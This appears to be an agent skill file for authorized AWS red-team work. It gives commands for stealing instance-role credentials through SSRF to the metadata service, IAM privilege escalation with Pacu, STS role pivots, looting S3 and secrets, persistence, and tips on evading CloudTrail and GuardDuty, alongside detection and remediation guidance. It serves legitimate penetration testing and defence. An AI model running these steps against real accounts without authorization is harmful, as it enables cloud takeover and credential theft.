---
name: godmode-aws
description: "AWS offensive testing for authorized cloud red-team and pentest engagements: IAM enumeration and privilege-escalation path finding (Pacu, enumerate-iam, IAMActionHunter), EC2 instance metadata abuse via SSRF (IMDSv1 vs IMDSv2 realities, X-Forwarded-For/open-proxy credential theft), S3 bucket and policy misconfiguration, Lambda and role-chaining (iam:PassRole), STS AssumeRole pivots across accounts, and persistence plus CloudTrail/GuardDuty evasion awareness. Covers credential triage, blast-radius mapping, and safe PoC. Load when you have AWS keys, an SSRF reaching 169.254.169.254, or any AWS surface in scope and need to enumerate, escalate, or pivot."
version: "1.0.0"
last_verified: "2026-12-25"
category: cloud
surface: "Amazon Web Services (AWS) account / IAM"
severity: critical
difficulty: advanced
triggers:
  - "aws pentest"
  - "aws privilege escalation"
  - "iam privesc"
  - "pacu"
  - "imds metadata"
  - "169.254.169.254"
  - "ssrf aws credentials"
  - "assume role pivot"
  - "s3 misconfiguration"
  - "iam passrole"
  - "aws persistence"
tags:
  - cloud
  - aws
  - iam
  - privilege-escalation
  - ssrf
  - metadata
mitre:
  - T1552.005
  - T1078.004
  - T1098.001
  - T1580
  - T1526
cwe:
  - CWE-269
  - CWE-918
  - CWE-1188
owasp:
  - "A10:2021"
  - "A01:2021"
capec:
  - CAPEC-664
  - CAPEC-122
tools:
  - pacu
  - aws-cli
  - enumerate-iam
  - iamactionhunter
  - scoutsuite
  - cloudfox
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-cloud-privesc
  - godmode-azure-entra
  - godmode-gcp
authorization: required
sources:
  - title: "RhinoSecurityLabs/pacu — AWS exploitation framework"
    url: "https://github.com/RhinoSecurityLabs/pacu"
    kind: tool
  - title: "RhinoSecurityLabs — AWS IAM Privilege Escalation methods"
    url: "https://github.com/RhinoSecurityLabs/AWS-IAM-Privilege-Escalation"
    kind: research
  - title: "AWS Security Blog — Defense in depth: IMDS, SSRF, open proxies"
    url: "https://aws.amazon.com/blogs/security/defense-in-depth-open-firewalls-reverse-proxies-ssrf-vulnerabilities-ec2-instance-metadata-service/"
    kind: docs
  - title: "Mandiant (Google Cloud) — Cloud metadata abuse (UNC2903)"
    url: "https://cloud.google.com/blog/topics/threat-intelligence/cloud-metadata-abuse-unc2903"
    date: "2021-09"
    kind: research
  - title: "HackTricks Cloud — AWS Pentesting"
    url: "https://cloud.hacktricks.xyz/pentesting-cloud/aws-security"
    kind: research
  - title: "CloudFox — cloud post-exploitation enumeration"
    url: "https://github.com/BishopFox/cloudfox"
    kind: tool
  - title: "MITRE ATT&CK — Cloud Instance Metadata API (T1552.005)"
    url: "https://attack.mitre.org/techniques/T1552/005/"
    kind: standard
---

# AWS — Offensive Testing Methodology

AWS compromise is rarely a single exploit; it's a chain of IAM relationships. You start with *some* credential — leaked keys, an SSRF that reaches the instance metadata service, a role assumed by a CI pipeline — and the engagement becomes: *what can this principal do, what can it become, and where can it pivot?* The identity graph (users, roles, policies, trust relationships, `PassRole`, `AssumeRole`) is the terrain. The winning approach is enumerate exhaustively, map privilege-escalation edges, pivot via STS, and prove impact with the least destructive read — while staying aware that CloudTrail and GuardDuty are watching.

> **Authorization:** Enumeration itself generates CloudTrail events and GuardDuty findings; privilege escalation and persistence modify the account. Only test within a written scope and an agreed account/region boundary. Never create backdoor principals or disable logging on a real account without explicit approval, and clean up everything you create. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Identify the principal** you hold: `aws sts get-caller-identity` — user vs. role, account ID, ARN.
2. **Enumerate permissions** broadly but quietly: `enumerate-iam` (brute API calls), then Pacu/CloudFox for the full picture.
3. **Map privilege-escalation edges** (Pacu `iam__privesc_scan`, IAMActionHunter) — `PassRole`+create, policy attach/version, assume-role, Lambda/EC2 run.
4. **Escalate** along the cleanest edge; **pivot** across accounts/roles via `sts:AssumeRole`.
5. **Hunt data/impact** (S3, Secrets Manager, SSM params) with least-privilege reads.
6. **Prove impact safely**, remove anything created, and report with least-privilege remediation.

---

## Reconnaissance & Surface Mapping

```bash
# Who am I? (the first command, always)
aws sts get-caller-identity
aws configure list                                   # which creds/profile are active
# Region & account context
aws ec2 describe-regions --query 'Regions[].RegionName' --output text

# Enumerate what this principal can do WITHOUT needing iam:Get* (brute-forces allowed APIs)
enumerate-iam --access-key AKIA... --secret-key ...  # andresriancho/enumerate-iam
# Full post-exploitation map (identities, resources, loot, attack paths)
cloudfox aws --profile engagement all                # BishopFox CloudFox
```

If you have an **SSRF** (not keys yet), the metadata service is the credential source — jump to the IMDS section.

Decision tree from `get-caller-identity`:
- **IAM user with access keys** → enumerate attached/inline policies, groups, `PassRole` targets.
- **Assumed role (ARN contains `assumed-role`)** → you're likely on EC2/Lambda/CI; check the trust policy and what it can assume next.
- **Minimal/denied** → focus on resource-policy misconfig (public S3, overly-permissive bucket/KMS policies) and SSRF rather than IAM.

---

## Detection & Triage

Every API call lands in CloudTrail; GuardDuty flags patterns like `Recon:IAMUser/*`, `UnauthorizedAccess`, credential exfiltration, and anomalous AssumeRole. Triage quietly:
- Prefer **read** calls (`list`/`get`/`describe`) spread over time to a burst of enumeration.
- `enumerate-iam` is loud (many denied calls = `AccessDenied` events) — in a stealth engagement, enumerate narrowly from known context instead.
- Note: calling from an unusual geo/IP vs. the principal's norm is itself a GuardDuty signal.

---

## Exploitation

### IMDS abuse via SSRF (the classic credential source)

An SSRF that reaches `169.254.169.254` yields the role credentials attached to the instance.

```bash
# IMDSv1 (no session token required) — a plain GET is enough; this is what SSRF loves
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/           # role name
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/<ROLE>     # creds JSON
# Also useful:
curl http://169.254.169.254/latest/user-data                                     # often has secrets
curl http://169.254.169.254/latest/dynamic/instance-identity/document            # account/region
```

**IMDSv2 reality (2026):** IMDSv2 requires a `PUT` to obtain a session token *and* a custom header (`X-aws-ec2-metadata-token`), then that token on the `GET`. Most SSRF primitives can only do GETs and can't set custom headers, so IMDSv2 blocks typical SSRF. AWS also refuses to issue tokens to requests carrying an `X-Forwarded-For` header (defeating open reverse-proxy abuse) and supports a low hop-limit so a container can't reach it.

```bash
# IMDSv2 (works from on-host code / full-request SSRF that can PUT + set headers)
TOKEN=$(curl -s -X PUT "http://169.254.169.254/latest/api/token" \
  -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" \
  http://169.254.169.254/latest/meta-data/iam/security-credentials/<ROLE>
```

When you can only GET: look for an SSRF primitive that forwards headers or a gadget (some proxies/libraries let you inject them), or pivot to a different initial access. Historically, IMDSv1 SSRF drove real intrusions (Mandiant's UNC2903 abused IMDS via an Adminer SSRF) — so if IMDSv1 is still enabled, it's a top finding on its own.

Once you have the role's temporary creds (`AccessKeyId`/`SecretAccessKey`/`Token`), export them and enumerate as that role:
```bash
export AWS_ACCESS_KEY_ID=... AWS_SECRET_ACCESS_KEY=... AWS_SESSION_TOKEN=...
aws sts get-caller-identity
```

### IAM privilege escalation

The escalation surface is well-catalogued (Rhino Security Labs documented 20+ methods). Pacu automates discovery.

```bash
pacu
> set_keys                                   # load the principal
> run iam__enum_permissions                  # what can I do?
> run iam__privesc_scan                      # find & (optionally) exploit escalation paths
```

Common escalation edges (confirm the exact permission before abusing):
- **`iam:CreatePolicyVersion`** (+ `--set-as-default`) → rewrite a policy you can edit to `*:*`.
- **`iam:AttachUserPolicy` / `AttachRolePolicy`** → attach `AdministratorAccess` to yourself.
- **`iam:PutUserPolicy` / `PutRolePolicy`** → inline an allow-all policy.
- **`iam:PassRole` + `ec2:RunInstances` / `lambda:CreateFunction` / `glue`/`cloudformation`** → launch a resource *with* a high-priv role and use it (`PassRole` is AWS's equivalent of "act as").
- **`iam:CreateAccessKey` on another user** → mint keys for a more privileged user.
- **`sts:AssumeRole`** where a role's trust policy is over-broad → become that role.
- **`lambda:UpdateFunctionCode`** on a function with a powerful execution role → inject code that runs as that role.

```bash
# IAMActionHunter — query "who/what can do action X" across the account (fills Pacu gaps)
iamactionhunter --profile engagement --query "iam:PutRolePolicy"
```

### STS AssumeRole & cross-account pivots

Roles are the pivots. Read trust policies to find roles you can assume (same- or cross-account), and chain.

```bash
aws iam list-roles --query 'Roles[].{n:RoleName,trust:AssumeRolePolicyDocument}'   # find assumable roles
aws sts assume-role --role-arn arn:aws:iam::<acct>:role/<role> --role-session-name x
# -> new temp creds; export and repeat (role chaining). Watch for OIDC/federated trust:
#    GitHub Actions / external-ID trust mistakes are a common cross-account edge (see godmode-cloud-privesc)
```

### S3 & resource-policy misconfig

```bash
# Public / misconfigured buckets (readable or writable policies, ACLs)
aws s3 ls s3://<bucket> --no-sign-request                 # anonymous read?
aws s3api get-bucket-policy --bucket <bucket>
aws s3api get-bucket-acl --bucket <bucket>
aws s3 cp s3://<bucket>/sensitive.file . --no-sign-request
# Writable bucket hosting a website/Lambda artifact => potential code injection
```

Also mine **Secrets Manager** / **SSM Parameter Store** (`get-secret-value`, `get-parameters --with-decryption`) — frequently more impactful than S3.

### Persistence (gate — only with explicit approval)

Awareness for detection/reporting: attackers create access keys, add trust-policy entries pointing at an external account, deploy a Lambda with an admin role, or add an inline allow-all policy. On an authorized test, document the *capability* and prefer a reversible, clearly-tagged artifact you remove at teardown rather than a stealthy backdoor.

---

## Current Techniques & Recent CVEs

| Date | Technique | Applies to | Notes / Source |
|---|---|---|---|
| ongoing | **IMDSv2 blocks most SSRF** (PUT + custom header + no XFF) | EC2 with IMDSv2 enforced | IMDSv1-still-enabled is the real finding; enforce v2 + hop-limit (AWS Security Blog) |
| ongoing | **IAM privesc via `PassRole`/policy-edit/assume-role** (20+ paths) | Over-permissive IAM | Pacu `iam__privesc_scan` + IAMActionHunter; scanners miss multi-principal paths (Rhino) |
| ongoing | **OIDC trust misconfig (GitHub Actions → AWS)** missing `sub` condition | Keyless CI roles | Cross-account/any-repo AssumeRole; AWS guardrail (2023/2025) blocks *new* bad roles only — see `godmode-cloud-privesc` |
| ongoing | **CloudFox / ScoutSuite** for fast loot + attack-path mapping | Any account | Post-exploitation enumeration at scale (BishopFox CloudFox) |
| historical | **IMDSv1 SSRF intrusions** (e.g. UNC2903 via Adminer SSRF) | Legacy IMDSv1 | Demonstrates real-world impact of unenforced v2 (Mandiant) |

Verify any CVE against the vendor advisory; most AWS findings are misconfiguration-driven, not CVE-driven.

---

## Proving Impact (Safe PoC)

- Demonstrate access with **`sts:GetCallerIdentity`** as the escalated/pivoted principal and a single benign read (e.g. list a non-sensitive bucket, read a planted canary secret) — not a full data dump.
- For IMDS, show the role name + that credentials *can* be retrieved; redact the secret in the report.
- For privesc, show the *edge* (e.g. you can `PutRolePolicy`) and, if you execute it, attach a clearly-named temporary policy you then detach — record both actions.
- Screenshot `get-caller-identity` before/after with timestamps. Remove every created key/policy/role/function at teardown and list them in the report.

---

## Detection / Defender View

- **CloudTrail:** `GetCallerIdentity` bursts; many `AccessDenied` (enumeration); `AssumeRole` from new IPs/geos; `CreateAccessKey`/`AttachUserPolicy`/`PutRolePolicy`/`CreatePolicyVersion`; `UpdateFunctionCode`; `PutBucketPolicy`.
- **GuardDuty:** `Recon:IAMUser/*`, `UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration` (role creds used off the instance — a strong IMDS-theft signal), `CredentialAccess`, `Policy:IAMUser/*`.
- **IMDS theft tell:** instance-role credentials used from an IP that is **not** the instance's → GuardDuty `InstanceCredentialExfiltration`.
- **Hunt:** new principals/keys without change tickets; trust-policy edits adding external accounts; `cloudtrail:StopLogging`/`DeleteTrail`; Access Analyzer findings for externally-shared resources.

## Remediation

- **Enforce IMDSv2** (`HttpTokens=required`) and set **`HttpPutResponseHopLimit=1`**; disable IMDS entirely where not needed. Fix the underlying SSRF.
- **Least privilege:** eliminate wildcard actions/resources; scope `PassRole` to specific roles; use permission boundaries and SCPs.
- **Harden role trust policies:** exact principals, `ExternalId` for third parties, and strict `sub`/`aud` conditions on OIDC federation (GitHub Actions).
- **S3:** enable Block Public Access account-wide; review bucket/KMS policies; enable Access Analyzer.
- **Secrets:** use Secrets Manager with rotation; never bake secrets into user-data/AMIs.
- **Detection:** multi-region CloudTrail with log-file validation, GuardDuty on, Access Analyzer, and alerting on the events above.

## Engagement Cheatsheet

```bash
# 1. identity + context
aws sts get-caller-identity
# 2. enumerate (quiet first)
cloudfox aws --profile engagement all
enumerate-iam --access-key AKIA... --secret-key ...
# 3. privesc paths
pacu -> set_keys -> run iam__enum_permissions -> run iam__privesc_scan
iamactionhunter --profile engagement --query "iam:PassRole"
# 4. IMDS via SSRF (if no keys) -> export temp creds -> re-enumerate
# 5. pivot via STS, loot Secrets/SSM/S3 with least-priv reads, clean up, report
```

## Pitfalls & OPSEC

- `enumerate-iam` and Pacu scans generate many `AccessDenied` events — loud; use narrowly in stealth engagements.
- Instance-role creds used off-instance trigger GuardDuty `InstanceCredentialExfiltration` — if stealth matters, operate *on* the instance or via SSM rather than exfiltrating keys.
- `PassRole` requires both the `PassRole` permission *and* a service action (`RunInstances`/`CreateFunction`) — one without the other is a dead end.
- Temporary STS creds expire (often 1h) — re-assume as needed; don't lose a chain mid-engagement.
- Cross-region: resources/trails differ per region — enumerate all in-scope regions.
- Always remove created keys/policies/roles/functions; leftover backdoors are findings against *you*.

## Key References

- MITRE ATT&CK T1552.005 (cloud metadata), T1078.004 (cloud accounts), T1098.001 (additional cloud creds); CWE-269/918/1188; OWASP A10:2021 (SSRF), A01:2021; CAPEC-664/122.
- RhinoSecurityLabs/pacu — https://github.com/RhinoSecurityLabs/pacu ; AWS IAM Privilege Escalation — https://github.com/RhinoSecurityLabs/AWS-IAM-Privilege-Escalation
- AWS Security Blog — IMDS / SSRF defense in depth — https://aws.amazon.com/blogs/security/defense-in-depth-open-firewalls-reverse-proxies-ssrf-vulnerabilities-ec2-instance-metadata-service/
- Mandiant — Cloud metadata abuse (UNC2903) — https://cloud.google.com/blog/topics/threat-intelligence/cloud-metadata-abuse-unc2903
- HackTricks Cloud — AWS — https://cloud.hacktricks.xyz/pentesting-cloud/aws-security ; CloudFox — https://github.com/BishopFox/cloudfox
